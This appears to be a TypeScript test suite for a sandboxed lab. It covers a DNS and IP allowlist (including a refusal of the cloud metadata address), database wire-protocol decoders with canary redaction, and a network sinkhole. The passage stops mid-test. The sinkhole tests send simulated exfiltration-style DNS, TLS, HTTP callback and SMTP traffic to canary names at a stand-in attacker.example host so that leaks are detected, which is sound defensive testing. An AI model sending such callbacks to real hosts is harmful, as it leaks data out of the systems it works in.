/**
 * KOVO-NEXT-P6BC: the SANDBOX-RULE `--dns` / `--ip` lab-bridge allowlist, the `kovo-db-tap` wire codecs + real tee
 * script over TCP loopback, and the `kovo-net-sinkhole` host stream over AF_UNIX (DNS / TLS SNI / HTTP / SMTP / raw).
 * No Docker: a SANDBOX-RULE-checked fake engine runs the trusted tee script as a local child process and answers peer
 * attestation; every byte path below the engine boundary is real.
 */
import assert from 'node:assert/strict'
import { mkdtempSync, rmSync } from 'node:fs'
import { connect } from 'node:net'
import type { Socket } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { after, describe, test } from 'node:test'
import type { TestContext } from 'node:test'
import { connect as tlsConnect } from 'node:tls'
import type { HostOrderStamp } from '../src/server/core/ports/kernel-host-ports.ts'
import { registerWatchedRunSecret } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import {
  LAB_DB_TAP_SCRIPT,
  planLabDbTap,
  startLabDbTap,
} from '../src/server/runtime/lab/lab-db-tap-sidecar.ts'
import type { DbWireWitness } from '../src/server/runtime/lab/lab-db-tap-sidecar.ts'
import { createDbWireDecoder } from '../src/server/runtime/lab/lab-db-wire-codecs.ts'
import type { DbWireEvent } from '../src/server/runtime/lab/lab-db-wire-codecs.ts'
import {
  labNetSinkholeIp,
  startLabNetSinkhole,
} from '../src/server/runtime/lab/lab-net-sinkhole-sidecar.ts'
import type { NetSinkholeWitness } from '../src/server/runtime/lab/lab-net-sinkhole-sidecar.ts'
import { buildLabContainerRunArgs } from '../src/server/runtime/lab/lab-proxy-container-args.ts'
import type { LabContainerRunArgsInput } from '../src/server/runtime/lab/lab-proxy-container-args.ts'
import type { DockerRunner } from '../src/server/runtime/lab/lab-proxy-spec.ts'
import { listenDisposableStream } from '../src/server/runtime/disposable-handles.ts'
import type { DisposableStreamListener } from '../src/server/runtime/disposable-handles.ts'
import { processHostOrderClock } from '../src/server/runtime/lab/physical-sensor-envelope.ts'
import { fromTest, spawnDisposable } from './helpers/disposable.ts'
import { LabRunWireSensors } from '../src/server/runtime/lab/lab-run-wire-sensors.ts'
import { assertSandboxRuleArgv } from '../src/server/runtime/lab/sandbox-rule.ts'
import { parseLabBridgeIpv4 } from '../src/server/runtime/lab/sandbox-rule-dns.ts'
import type { LabBridgeIpv4 } from '../src/server/runtime/lab/sandbox-rule-dns.ts'
import { ROOTFUL_DOCKER_PLAN } from './helpers/relay-portability-plans.ts'

const scratch = mkdtempSync(join(tmpdir(), 'kovo-p6bc-'))
after(() => rmSync(scratch, { recursive: true, force: true }))

const RUN_ID = 'run-p6bc'
const NETWORK = 'kovo-lab-p6bc'
const OWNER = { 'dev.kovo.owner-pid': '4242' }
const USER = `${process.getuid?.() ?? 1000}:${process.getgid?.() ?? 1000}`

function bridgeIp(value: string): LabBridgeIpv4 {
  const parsed = parseLabBridgeIpv4(value)
  return parsed.kind === 'admitted' ? parsed.ip : assert.fail(`${value}: ${parsed.reason}`)
}

function runInput(overrides: Partial<LabContainerRunArgsInput> = {}): LabContainerRunArgsInput {
  return {
    containerName: 'kovo-lab-app-1',
    networkName: NETWORK,
    runId: RUN_ID,
    serviceName: 'app',
    imageName: 'node:24-bookworm-slim',
    cmd: ['node', 'server.js'],
    internalPort: 8080,
    mountArgs: [],
    env: {},
    extraEnv: {},
    memoryLimit: '512m',
    cpus: '1',
    pidsLimit: 128,
    user: '1000:1000',
    resolver: { kind: 'engine_internal', reason: 'sinkhole_not_bound' },
    networkIdentity: { kind: 'service_aliases' },
    ...overrides,
  }
}

/** Insert `extra` flags just before the `--` image separator of a run argv. */
function withFlags(extra: readonly string[]): string[] {
  const base = buildLabContainerRunArgs(runInput())
  const sep = base.indexOf('--')
  return [...base.slice(0, sep), ...extra, ...base.slice(sep)]
}

// ===========================================================================
// SANDBOX-RULE --dns / --ip
// ===========================================================================

describe('SANDBOX-RULE --dns admits only the lab-bridge sinkhole', () => {
  const refused = [
    '8.8.8.8',
    '1.1.1.1',
    '127.0.0.1',
    '169.254.169.254',
    '10.0.0.1',
    '192.168.1.1',
    '172.17.0.1',
    '0.0.0.0',
    '10.220.64.1', // one past the /18 lab pool
    '10.221.0.1',
    '10.220.0.0', // pool network address
    '10.220.63.255', // pool broadcast address
    '010.220.0.1', // octal spelling to inet_aton
    '10.220.1', // short form
    '0x0a.0xdc.0.1',
    '10.220.0.256',
    ' 10.220.0.1',
    '::1',
    'fe80::1',
    'sinkhole',
    '',
  ]
  for (const value of refused) {
    test(`refuses --dns ${JSON.stringify(value)} (both spellings)`, () => {
      for (const flags of [['--dns', value], [`--dns=${value}`]]) {
        assert.throws(
          () => assertSandboxRuleArgv(withFlags(flags), 'lab'),
          /SANDBOX-RULE violation \[forbidden_value\] run: --dns: --dns only names the run's lab-bridge sinkhole/,
        )
      }
    })
  }

  test('admits a lab-bridge pool host address, and the builder emits it from the sinkhole resolver', () => {
    for (const value of ['10.220.0.1', '10.220.4.14', '10.220.63.254'])
      assert.equal(assertSandboxRuleArgv(withFlags(['--dns', value]), 'lab'), 'run')
    const argv = buildLabContainerRunArgs(
      runInput({ resolver: { kind: 'lab_sinkhole', ip: bridgeIp('10.220.4.14') } }),
    )
    assert.deepEqual(argv.slice(argv.indexOf('--dns'), argv.indexOf('--dns') + 2), [
      '--dns',
      '10.220.4.14',
    ])
    assert.equal(assertSandboxRuleArgv(argv, 'lab'), 'run')
    assert.equal(
      buildLabContainerRunArgs(runInput()).includes('--dns'),
      false,
      'no sinkhole: no --dns',
    )
  })

  test('--ip pins only a lab-bridge pool address', () => {
    for (const value of ['8.8.8.8', '127.0.0.1', '169.254.169.254', '10.0.0.1', '10.220.64.0'])
      assert.throws(
        () => assertSandboxRuleArgv(withFlags(['--ip', value]), 'lab'),
        /--ip only pins a lab-bridge/,
      )
    assert.equal(assertSandboxRuleArgv(withFlags(['--ip', '10.220.4.14']), 'lab'), 'run')
  })

  test('a DB behind a tap answers no network alias; its tap takes them over', () => {
    const tapped = buildLabContainerRunArgs(
      runInput({
        serviceName: 'db',
        networkAliases: ['postgres'],
        networkIdentity: { kind: 'behind_db_tap' },
      }),
    )
    assert.equal(tapped.includes('--network-alias'), false)
    assert.deepEqual(planLabDbTap({ kind: 'postgres', isPrimary: false }), {
      kind: 'tapped',
      protocol: 'postgres',
    })
    assert.deepEqual(planLabDbTap({ kind: 'mariadb', isPrimary: false }), {
      kind: 'tapped',
      protocol: 'mysql',
    })
    assert.equal(planLabDbTap({ kind: 'postgres', isPrimary: true }).kind, 'untapped')
    assert.equal(planLabDbTap({ kind: 'sqlite', isPrimary: false }).kind, 'untapped')
    assert.equal(planLabDbTap({ kind: null, isPrimary: false }).kind, 'untapped')
    const unarmed = new LabRunWireSensors(async () => undefined).launchPlanFor('no-such-run', {
      kind: 'postgres',
      isPrimary: false,
    })
    assert.deepEqual(
      unarmed.networkIdentity,
      { kind: 'service_aliases' },
      'no armed run: the DB keeps its aliases',
    )
    assert.equal(unarmed.tap.kind, 'untapped')
  })

  test('the sinkhole pins the top host address of its own bridge block', () => {
    assert.equal(labNetSinkholeIp('10.220.4.0/28'), '10.220.4.14')
    assert.equal(labNetSinkholeIp('10.220.8.0/26'), '10.220.8.62')
    assert.throws(() => labNetSinkholeIp('192.168.0.0/28'), /outside the 10\.220\.0\.0\/18/)
  })
})

// ===========================================================================
// Wire codecs (pure)
// ===========================================================================

function pgStartup(params: Record<string, string>): Buffer {
  const body = Buffer.from(
    Object.entries(params)
      .map(([k, v]) => `${k}\0${v}\0`)
      .join('') + '\0',
  )
  const head = Buffer.alloc(8)
  head.writeInt32BE(8 + body.length)
  head.writeInt32BE(196_608, 4)
  return Buffer.concat([head, body])
}

function pgMessage(tag: string, body: Buffer): Buffer {
  const head = Buffer.alloc(5)
  head.write(tag, 0, 'latin1')
  head.writeInt32BE(4 + body.length, 1)
  return Buffer.concat([head, body])
}

const cstr = (s: string): Buffer => Buffer.from(`${s}\0`)
const i16 = (n: number): Buffer => Buffer.from([(n >> 8) & 0xff, n & 0xff])
const i32 = (n: number): Buffer => {
  const b = Buffer.alloc(4)
  b.writeInt32BE(n)
  return b
}

function pgBind(): Buffer {
  return pgMessage(
    'B',
    Buffer.concat([
      cstr(''),
      cstr('s1'),
      i16(2),
      i16(0),
      i16(1),
      i16(2),
      i32(-1),
      i32(3),
      Buffer.from([1, 2, 3]),
      i16(0),
    ]),
  )
}

function mysqlPacket(seq: number, payload: Buffer): Buffer {
  const head = Buffer.alloc(4)
  head.writeUIntLE(payload.length, 0, 3)
  head[3] = seq
  return Buffer.concat([head, payload])
}

function mysqlHandshakeResponse(user: string, database: string): Buffer {
  const caps = Buffer.alloc(4)
  caps.writeUInt32LE(0x8 | 0x8000 | 0x200)
  const auth = Buffer.from('0123456789abcdef0123')
  return Buffer.concat([
    caps,
    Buffer.alloc(4),
    Buffer.from([33]),
    Buffer.alloc(23),
    cstr(user),
    Buffer.from([auth.length]),
    auth,
    cstr(database),
  ])
}

function bsonDoc(entries: ReadonlyArray<readonly [string, string | 'empty_doc']>): Buffer {
  const parts = entries.map(([key, value]) => {
    if (value === 'empty_doc')
      return Buffer.concat([Buffer.from([0x03]), cstr(key), i32le(5), Buffer.from([0])])
    const str = cstr(value)
    return Buffer.concat([Buffer.from([0x02]), cstr(key), i32le(str.length), str])
  })
  const body = Buffer.concat(parts)
  return Buffer.concat([i32le(4 + body.length + 1), body, Buffer.from([0])])
}

function i32le(n: number): Buffer {
  const b = Buffer.alloc(4)
  b.writeInt32LE(n)
  return b
}

function mongoOpMsg(body: Buffer, sequence: { id: string; docs: Buffer[] } | null): Buffer {
  const sections = [Buffer.from([0]), body]
  if (sequence) {
    const docs = Buffer.concat(sequence.docs)
    const id = cstr(sequence.id)
    sections.push(Buffer.from([1]), i32le(4 + id.length + docs.length), id, docs)
  }
  const payload = Buffer.concat([i32le(0), ...sections])
  return Buffer.concat([i32le(16 + payload.length), i32le(7), i32le(0), i32le(2013), payload])
}

/** Feed `chunks` byte-by-byte-ish (split in two) and collect the decoded events. */
function decodeAll(
  protocol: Parameters<typeof createDbWireDecoder>[0],
  chunks: ReadonlyArray<readonly ['client' | 'server', Buffer]>,
): DbWireEvent[] {
  const decoder = createDbWireDecoder(protocol)
  const out: DbWireEvent[] = []
  for (const [dir, bytes] of chunks) {
    const mid = Math.floor(bytes.length / 2)
    out.push(
      ...decoder.push(dir, bytes.subarray(0, mid)),
      ...decoder.push(dir, bytes.subarray(mid)),
    )
  }
  return [...out, ...decoder.end(true)]
}

describe('db wire codecs decode from framing alone', () => {
  test('Postgres v3: SSLRequest refused, startup, Query, Parse, Bind (null / text / binary)', () => {
    const ssl = Buffer.concat([i32(8), i32(80_877_103)])
    const events = decodeAll('postgres', [
      ['client', ssl],
      ['server', Buffer.from('N')],
      ['client', pgStartup({ user: 'app', database: 'appdb' })],
      ['server', pgMessage('R', i32(0))],
      ['client', pgMessage('Q', cstr("SELECT * FROM notes WHERE id = 'n-1'"))],
      [
        'client',
        pgMessage(
          'P',
          Buffer.concat([cstr('s1'), cstr('SELECT $1, $2'), i16(2), i32(25), i32(17)]),
        ),
      ],
      ['client', pgBind()],
      ['client', pgMessage('X', Buffer.alloc(0))],
    ])
    assert.deepEqual(events, [
      { protocol: 'postgres', message: 'startup', user: 'app', database: 'appdb' },
      { protocol: 'postgres', message: 'query', sql: "SELECT * FROM notes WHERE id = 'n-1'" },
      {
        protocol: 'postgres',
        message: 'parse',
        statement: 's1',
        sql: 'SELECT $1, $2',
        paramTypeOids: [25, 17],
      },
      {
        protocol: 'postgres',
        message: 'bind',
        portal: '',
        statement: 's1',
        params: [{ kind: 'null' }, { kind: 'binary', base64: 'AQID' }],
      },
    ])
  })

  test('Postgres: an accepted TLS upgrade is reported opaque and later bytes are never decoded', () => {
    const events = decodeAll('postgres', [
      ['client', Buffer.concat([i32(8), i32(80_877_103)])],
      ['server', Buffer.from('S')],
      ['client', Buffer.from([0x16, 0x03, 0x01, 0x00, 0x05, 1, 2, 3, 4, 5])],
    ])
    assert.deepEqual(events, [{ protocol: 'postgres', kind: 'opaque', reason: 'tls_upgrade' }])
  })

  test('MySQL: handshake, auth OK, COM_QUERY, COM_STMT_PREPARE, COM_STMT_EXECUTE, COM_INIT_DB', () => {
    const execute = Buffer.alloc(10)
    execute[0] = 0x17
    execute.writeUInt32LE(7, 1)
    const events = decodeAll('mysql', [
      ['server', mysqlPacket(0, Buffer.from([10, ...Buffer.from('8.0.0\0')]))],
      ['client', mysqlPacket(1, mysqlHandshakeResponse('app', 'appdb'))],
      ['server', mysqlPacket(2, Buffer.from([0, 0, 0, 2, 0, 0, 0]))],
      [
        'client',
        mysqlPacket(
          0,
          Buffer.concat([Buffer.from([0x03]), Buffer.from('SELECT 1 FROM t WHERE o = 7')]),
        ),
      ],
      [
        'client',
        mysqlPacket(0, Buffer.concat([Buffer.from([0x16]), Buffer.from('SELECT ? FROM t')])),
      ],
      ['client', mysqlPacket(0, execute)],
      ['client', mysqlPacket(0, Buffer.concat([Buffer.from([0x02]), Buffer.from('other')]))],
    ])
    assert.deepEqual(events, [
      { protocol: 'mysql', command: 'handshake', user: 'app', database: 'appdb' },
      { protocol: 'mysql', command: 'query', sql: 'SELECT 1 FROM t WHERE o = 7' },
      { protocol: 'mysql', command: 'stmt_prepare', sql: 'SELECT ? FROM t' },
      { protocol: 'mysql', command: 'stmt_execute', statementId: 7 },
      { protocol: 'mysql', command: 'init_db', schema: 'other' },
    ])
  })

  test('MySQL: client data before the auth OK is never read as a command', () => {
    const events = decodeAll('mysql', [
      ['client', mysqlPacket(1, mysqlHandshakeResponse('app', 'appdb'))],
      ['server', mysqlPacket(2, Buffer.from([0xfe, ...Buffer.from('caching_sha2_password\0')]))],
      ['client', mysqlPacket(3, Buffer.concat([Buffer.from([0x03]), Buffer.from('auth-bytes')]))],
    ])
    assert.deepEqual(events, [
      { protocol: 'mysql', command: 'handshake', user: 'app', database: 'appdb' },
    ])
  })

  test('Mongo OP_MSG: command, $db, collection and document sequences', () => {
    const body = bsonDoc([
      ['insert', 'notes'],
      ['filter', 'empty_doc'],
      ['$db', 'app'],
    ])
    const doc = bsonDoc([['owner', 'u-1']])
    const events = decodeAll('mongo', [
      ['client', mongoOpMsg(body, { id: 'documents', docs: [doc, doc] })],
    ])
    assert.deepEqual(events, [
      {
        protocol: 'mongo',
        opCode: 'op_msg',
        command: 'insert',
        database: 'app',
        collection: 'notes',
        sequences: [{ identifier: 'documents', documents: 2 }],
      },
    ])
  })

  test('Redis RESP arrays and inline commands; a non-bulk element fails closed and stops decoding', () => {
    assert.deepEqual(
      decodeAll('redis', [
        ['client', Buffer.from('*3\r\n$3\r\nSET\r\n$5\r\nk:u-1\r\n$4\r\na\r\nb\r\n')],
        ['server', Buffer.from('+OK\r\n')],
        ['client', Buffer.from('PING  hello\r\n')],
      ]),
      [
        { protocol: 'redis', args: ['SET', 'k:u-1', 'a\r\nb'] },
        { protocol: 'redis', args: ['PING', 'hello'] },
      ],
    )
    const failed = decodeAll('redis', [
      ['client', Buffer.from('*2\r\n:1\r\n')],
      ['client', Buffer.from('*1\r\n$4\r\nPING\r\n')],
    ])
    assert.equal(failed.length, 1)
    assert.equal(failed[0] && 'kind' in failed[0] ? failed[0].kind : null, 'decode_failed')
  })

  test('a stream that dies mid-message reports the truncation, never a partial event', () => {
    const decoder = createDbWireDecoder('postgres')
    decoder.push('client', pgStartup({ user: 'app' }))
    const half = pgMessage('Q', cstr('SELECT 1')).subarray(0, 7)
    assert.deepEqual(decoder.push('client', half), [])
    assert.deepEqual(decoder.end(false), [
      { protocol: 'postgres', kind: 'stream_truncated', bufferedBytes: 7 },
    ])
  })
})

// ===========================================================================
// Fake engine: SANDBOX-RULE-checked, runs the tee locally, answers attestation
// ===========================================================================

interface FakeEngine {
  readonly docker: DockerRunner
  readonly runs: string[][]
}

/** `teeRoute`: where the local tee listens and which local upstream port stands in for the DB container. */
function fakeEngine(input: {
  readonly t: Pick<TestContext, 'after'>
  readonly peerLabels: Record<string, string>
  readonly sensorDir: string
  readonly teeRoute?: { readonly listenPort: number; readonly upstreamPort: number }
}): FakeEngine {
  const runs: string[][] = []
  const docker: DockerRunner = async (args, _signal, role) => {
    assertSandboxRuleArgv(args, role ?? 'lab')
    if (args[0] === 'run') {
      runs.push(args)
      const script = args.indexOf(LAB_DB_TAP_SCRIPT)
      if (script >= 0 && input.teeRoute) {
        const sock = (args[script + 4] ?? '').replace('/kovo-proxy', input.sensorDir)
        const { listenPort, upstreamPort } = input.teeRoute
        spawnDisposable(
          input.t,
          process.execPath,
          ['-e', LAB_DB_TAP_SCRIPT, String(listenPort), '127.0.0.1', String(upstreamPort), sock],
          { stdio: ['ignore', 'ignore', 'inherit'] },
        )
        await waitForPort(listenPort)
      }
      return ''
    }
    if (args[0] === 'exec') return ''
    if (args[0] === 'network' && args[1] === 'inspect')
      return JSON.stringify({ cid1234: { Name: 'kovo-lab-app-1', IPv4Address: '127.0.0.1/8' } })
    if (args[0] === 'inspect') return JSON.stringify(input.peerLabels)
    return ''
  }
  return { docker, runs }
}

async function waitForPort(port: number): Promise<void> {
  for (;;) {
    const ok = await new Promise<boolean>(resolve => {
      const s = connect(port, '127.0.0.1', () => {
        s.destroy()
        resolve(true)
      })
      s.on('error', () => resolve(false))
    })
    if (ok) return
    await new Promise(r => setTimeout(r, 20))
  }
}

async function freePort(t: Pick<TestContext, 'after'>): Promise<number> {
  const probe = await listenDisposableStream(fromTest(t), socket => socket.destroy(), { port: 0 })
  await probe.close()
  return probe.kind === 'tcp' ? probe.port : assert.fail('expected a TCP listener')
}

async function until<T>(read: () => T[], predicate: (items: T[]) => boolean): Promise<T[]> {
  for (;;) {
    const items = read()
    if (predicate(items)) return items
    await new Promise(r => setTimeout(r, 10))
  }
}

const strictlyOrdered = (stamps: readonly HostOrderStamp[]): boolean =>
  stamps.every((s, i) => i === 0 || BigInt(s.monotonicNs) > BigInt(stamps[i - 1]!.monotonicNs))

const RUN_LABELS = { 'dev.kovo.lab': '1', 'dev.kovo.run': RUN_ID }

/** A stand-in DB upstream: replies to each client chunk via `reply`. */
function fakeUpstream(
  t: Pick<TestContext, 'after'>,
  reply: (chunk: Buffer, socket: Socket) => void,
  greet?: Buffer,
): Promise<DisposableStreamListener> {
  const onConnection = (socket: Socket): void => {
    if (greet) socket.write(greet)
    socket.on('data', (chunk: Buffer) => reply(chunk, socket))
    socket.on('error', () => socket.destroy())
  }
  return listenDisposableStream(fromTest(t), onConnection, { port: 0 })
}

async function withTap(
  t: Pick<TestContext, 'after'>,
  protocol: 'postgres' | 'mysql' | 'redis',
  upstream: DisposableStreamListener,
  peerLabels: Record<string, string>,
  client: (port: number) => Promise<void>,
  done: (witnesses: DbWireWitness[]) => boolean,
): Promise<{ witnesses: DbWireWitness[]; engine: FakeEngine }> {
  const sensorDir = mkdtempSync(join(scratch, 's-'))
  const listenPort = await freePort(t)
  const upstreamPort =
    upstream.kind === 'tcp' ? upstream.port : assert.fail('expected a TCP upstream')
  const engine = fakeEngine({ t, peerLabels, sensorDir, teeRoute: { listenPort, upstreamPort } })
  const witnesses: DbWireWitness[] = []
  const tap = await startLabDbTap(engine.docker, {
    portability: ROOTFUL_DOCKER_PLAN,
    runId: RUN_ID,
    networkName: NETWORK,
    service: 'db',
    aliases: ['db', 'postgres'],
    protocol,
    port: listenPort,
    upstreamContainer: 'kovo-lab-db-abc',
    sensorDir,
    image: 'node:24-bookworm-slim',
    user: USER,
    ownerLabels: OWNER,
    signal: undefined,
    onContainerNamed: () => undefined,
    emit: (kind, _message, detail) => {
      if (kind === 'lab.db_tap.witness') witnesses.push(detail as unknown as DbWireWitness)
    },
    onObservation: () => undefined,
  })
  try {
    await client(listenPort)
    await until(() => witnesses, done)
  } finally {
    await tap.close()
    await upstream.close()
  }
  return { witnesses, engine }
}

function talk(port: number, steps: ReadonlyArray<Buffer>, awaitReplies: boolean): Promise<void> {
  return new Promise((resolve, reject) => {
    const socket = connect(port, '127.0.0.1')
    let i = 0
    const next = (): void => {
      const step = steps[i++]
      if (step === undefined) return void socket.end()
      socket.write(step)
      if (!awaitReplies) next()
    }
    socket.on('connect', next)
    if (awaitReplies) socket.on('data', next)
    socket.on('close', () => resolve())
    socket.on('error', reject)
  })
}

describe('kovo-db-tap: the real tee script over TCP loopback, host-decoded and sealed', () => {
  test('Postgres Query + Parse witnesses are attested, host-ordered, tagged and redacted of watched canaries', async t => {
    const dispose = registerWatchedRunSecret(RUN_ID, {
      secretKind: 'principal_b_canary',
      value: 'canary-p6bc-7f3a',
    })
    try {
      const upstream = await fakeUpstream(
        t,
        (_chunk, socket) => void socket.write(pgMessage('Z', Buffer.from('I'))),
      )
      const { witnesses, engine } = await withTap(
        t,
        'postgres',
        upstream,
        RUN_LABELS,
        port =>
          talk(
            port,
            [
              pgStartup({ user: 'app', database: 'appdb' }),
              pgMessage('Q', cstr("SELECT body FROM notes WHERE owner = 'canary-p6bc-7f3a'")),
              pgMessage('P', Buffer.concat([cstr(''), cstr('SELECT 1'), i16(0)])),
              pgMessage('X', Buffer.alloc(0)),
            ],
            true,
          ),
        ws => ws.length >= 3,
      )
      assert.deepEqual(
        witnesses.map(w => w.event),
        [
          { protocol: 'postgres', message: 'startup', user: 'app', database: 'appdb' },
          {
            protocol: 'postgres',
            message: 'query',
            sql: "SELECT body FROM notes WHERE owner = '[kovo-watched-run-secret]'",
          },
          {
            protocol: 'postgres',
            message: 'parse',
            statement: '',
            sql: 'SELECT 1',
            paramTypeOids: [],
          },
        ],
      )
      assert.deepEqual(
        witnesses.map(w => w.orderEpochId),
        witnesses.map(() => processHostOrderClock().orderEpochId),
      )
      assert.ok(strictlyOrdered(witnesses))
      for (const w of witnesses) {
        assert.deepEqual(w.peer, {
          kind: 'attested',
          containerId: 'cid1234',
          containerName: 'kovo-lab-app-1',
        })
        assert.equal(w.peerIp, '127.0.0.1')
        assert.equal(w.runId, RUN_ID)
      }
      assert.deepEqual(witnesses[0]?.watchedSecrets, [])
      assert.equal(witnesses[1]?.watchedSecrets.length, 1)
      assert.equal(witnesses[1]?.watchedSecrets[0]?.secretKind, 'principal_b_canary')
      assert.equal(JSON.stringify(witnesses).includes('canary-p6bc-7f3a'), false)
      const run = engine.runs[0] ?? []
      assert.equal(run.includes('--read-only') && run.includes('ALL') && run.includes('none'), true)
      assert.deepEqual(
        run.filter((_, i) => run[i - 1] === '--network-alias'),
        ['db', 'postgres'],
      )
    } finally {
      dispose()
    }
  })

  test('MySQL COM_QUERY through the tee', async t => {
    const greeting = mysqlPacket(0, Buffer.from([10, ...Buffer.from('8.0.0\0')]))
    const upstream = await fakeUpstream(
      t,
      (chunk, socket) => {
        socket.write(mysqlPacket(2, Buffer.from([0, 0, 0, 2, 0, 0, 0])))
      },
      greeting,
    )
    const { witnesses } = await withTap(
      t,
      'mysql',
      upstream,
      RUN_LABELS,
      port =>
        talk(
          port,
          [
            mysqlPacket(1, mysqlHandshakeResponse('app', 'appdb')),
            mysqlPacket(
              0,
              Buffer.concat([
                Buffer.from([0x03]),
                Buffer.from('SELECT * FROM invoices WHERE id = 9'),
              ]),
            ),
            mysqlPacket(0, Buffer.from([0x01])),
          ],
          true,
        ),
      ws => ws.length >= 2,
    )
    assert.deepEqual(
      witnesses.map(w => w.event),
      [
        { protocol: 'mysql', command: 'handshake', user: 'app', database: 'appdb' },
        { protocol: 'mysql', command: 'query', sql: 'SELECT * FROM invoices WHERE id = 9' },
      ],
    )
  })

  test('Redis RESP through the tee; a foreign-run peer is never attested (0% FP)', async t => {
    const upstream = await fakeUpstream(t, (_chunk, socket) => socket.write('+OK\r\n'))
    const { witnesses } = await withTap(
      t,
      'redis',
      upstream,
      { 'dev.kovo.lab': '1', 'dev.kovo.run': 'some-other-run' },
      port => talk(port, [Buffer.from('*2\r\n$3\r\nGET\r\n$7\r\nsess:u1\r\n')], false),
      ws => ws.length >= 1,
    )
    assert.deepEqual(witnesses[0]?.event, { protocol: 'redis', args: ['GET', 'sess:u1'] })
    assert.equal(witnesses[0]?.peer.kind, 'rejected')
    assert.equal(
      witnesses[0]?.peer.kind === 'rejected' ? witnesses[0].peer.reason : null,
      'peer_foreign_run',
    )
  })
})

// ===========================================================================
// kovo-net-sinkhole host stream (the trusted sidecar's preamble, written directly)
// ===========================================================================

function preamble(transport: 1 | 2, localPort: number): Buffer {
  const b = Buffer.alloc(9)
  b[0] = transport
  Buffer.from([127, 0, 0, 1]).copy(b, 1)
  b.writeUInt16BE(40_000, 5)
  b.writeUInt16BE(localPort, 7)
  return b
}

function dnsQuery(name: string, qtype: number, flags = 0x0100): Buffer {
  const labels = name.split('.').map(l => Buffer.concat([Buffer.from([l.length]), Buffer.from(l)]))
  const header = Buffer.alloc(12)
  header.writeUInt16BE(0xbeef, 0)
  header.writeUInt16BE(flags, 2)
  header.writeUInt16BE(1, 4)
  return Buffer.concat([header, ...labels, Buffer.from([0]), i16(qtype), i16(1)])
}

function framed(msg: Buffer): Buffer {
  return Buffer.concat([i16(msg.length), msg])
}

async function withSinkhole(
  t: Pick<TestContext, 'after'>,
  body: (socketPath: string, witnesses: NetSinkholeWitness[]) => Promise<void>,
): Promise<{ witnesses: NetSinkholeWitness[]; engine: FakeEngine }> {
  const sensorDir = mkdtempSync(join(scratch, 'n-'))
  const engine = fakeEngine({ t, peerLabels: RUN_LABELS, sensorDir })
  const witnesses: NetSinkholeWitness[] = []
  const sinkhole = await startLabNetSinkhole(engine.docker, {
    portability: ROOTFUL_DOCKER_PLAN,
    runId: RUN_ID,
    networkName: NETWORK,
    subnet: '10.220.4.0/28',
    sensorDir,
    image: 'node:24-bookworm-slim',
    user: USER,
    ownerLabels: OWNER,
    signal: undefined,
    onContainerNamed: () => undefined,
    emit: (kind, _message, detail) => {
      if (kind === 'lab.net_sinkhole.witness')
        witnesses.push(detail as unknown as NetSinkholeWitness)
    },
  })
  try {
    await body(join(sensorDir, 'sink.sock'), witnesses)
  } finally {
    await sinkhole.close()
  }
  return { witnesses, engine }
}

/** Open one sidecar stream: write the preamble + `payload`, collect every reply byte until the host closes. */
function stream(
  socketPath: string,
  head: Buffer,
  payload: Buffer,
  untilBytes?: number,
): Promise<Buffer> {
  return new Promise((resolve, reject) => {
    const socket = connect(socketPath)
    const chunks: Buffer[] = []
    socket.on('connect', () => socket.write(Buffer.concat([head, payload])))
    socket.on('data', (chunk: Buffer) => {
      chunks.push(chunk)
      const got = Buffer.concat(chunks)
      if (untilBytes !== undefined && got.length >= untilBytes) socket.end()
    })
    socket.on('close', () => resolve(Buffer.concat(chunks)))
    socket.on('error', reject)
  })
}

describe('kovo-net-sinkhole: host-decoded DNS / TLS SNI / HTTP / SMTP / raw TCP witnesses', () => {
  test('RFC 1035: A answers the pinned sinkhole address, AAAA gets NODATA, a response-bit query is refused', async t => {
    const { witnesses, engine } = await withSinkhole(t, async socketPath => {
      const a = await stream(
        socketPath,
        preamble(1, 53),
        framed(dnsQuery('canary-x1.attacker.example', 1)),
        2,
      )
      const answer = a.subarray(2)
      assert.equal(answer.readUInt16BE(0), 0xbeef)
      assert.equal(answer.readUInt16BE(2) & 0x800f, 0x8000, 'QR set, NOERROR')
      assert.equal(answer.readUInt16BE(6), 1, 'one answer')
      assert.deepEqual([...answer.subarray(answer.length - 4)], [10, 220, 4, 14])
      const aaaa = await stream(
        socketPath,
        preamble(1, 53),
        framed(dnsQuery('canary-x1.attacker.example', 28)),
        2,
      )
      assert.equal(aaaa.subarray(2).readUInt16BE(6), 0, 'NODATA')
      const bad = await stream(
        socketPath,
        preamble(1, 53),
        framed(dnsQuery('x.example', 1, 0x8000)),
        2,
      )
      assert.equal(bad.subarray(2).readUInt16BE(2) & 0xf, 1, 'FORMERR')
    })
    assert.deepEqual(
      witnesses.map(w => w.event),
      [
        {
          kind: 'dns_query',
          transport: 'udp',
          qname: 'canary-x1.attacker.example',
          qtype: 1,
          qclass: 1,
          answer: 'sinkhole_a',
        },
        {
          kind: 'dns_query',
          transport: 'udp',
          qname: 'canary-x1.attacker.example',
          qtype: 28,
          qclass: 1,
          answer: 'nodata',
        },
        { kind: 'dns_refused', transport: 'udp', rcode: 1, detail: 'QR bit set on a query' },
      ],
    )
    for (const w of witnesses) {
      assert.equal(w.peer.kind, 'attested')
      assert.equal(w.sinkholeIp, '10.220.4.14')
    }
    const run = engine.runs[0] ?? []
    assert.deepEqual(run.slice(run.indexOf('--ip'), run.indexOf('--ip') + 2), [
      '--ip',
      '10.220.4.14',
    ])
  })

  test('TLS ClientHello SNI, HTTP Host, SMTP envelope + body, raw TCP payload, bare connect', async t => {
    const { witnesses } = await withSinkhole(t, async (socketPath, live) => {
      await new Promise<void>((resolve, reject) => {
        const raw = connect(socketPath, () => {
          raw.write(preamble(2, 443))
          const tls = tlsConnect({
            socket: raw,
            servername: 'canary-sni.attacker.example',
            rejectUnauthorized: false,
          })
          tls.on('error', () => resolve())
          tls.on('close', () => resolve())
        })
        raw.on('error', reject)
      })
      const http = await stream(
        socketPath,
        preamble(2, 80),
        Buffer.from('GET /cb?t=canary-h HTTP/1.1\r\nHOST: canary-h.attacker.example\r\n\r\n'),
      )
      assert.match(http.toString('latin1'), /^HTTP\/1\.1 204 No Content\r\n/)
      const smtp = await stream(
        socketPath,
        preamble(2, 25),
        Buffer.from(
          'EHLO app\r\nMAIL FROM:<a@app.test>\r\nRCPT TO:<canary-m@attacker.example>\r\nDATA\r\nSubject: hi\r\n\r\nbody\r\n.\r\nQUIT\r\n',
        ),
      )
      assert.match(
        smtp.toString('latin1'),
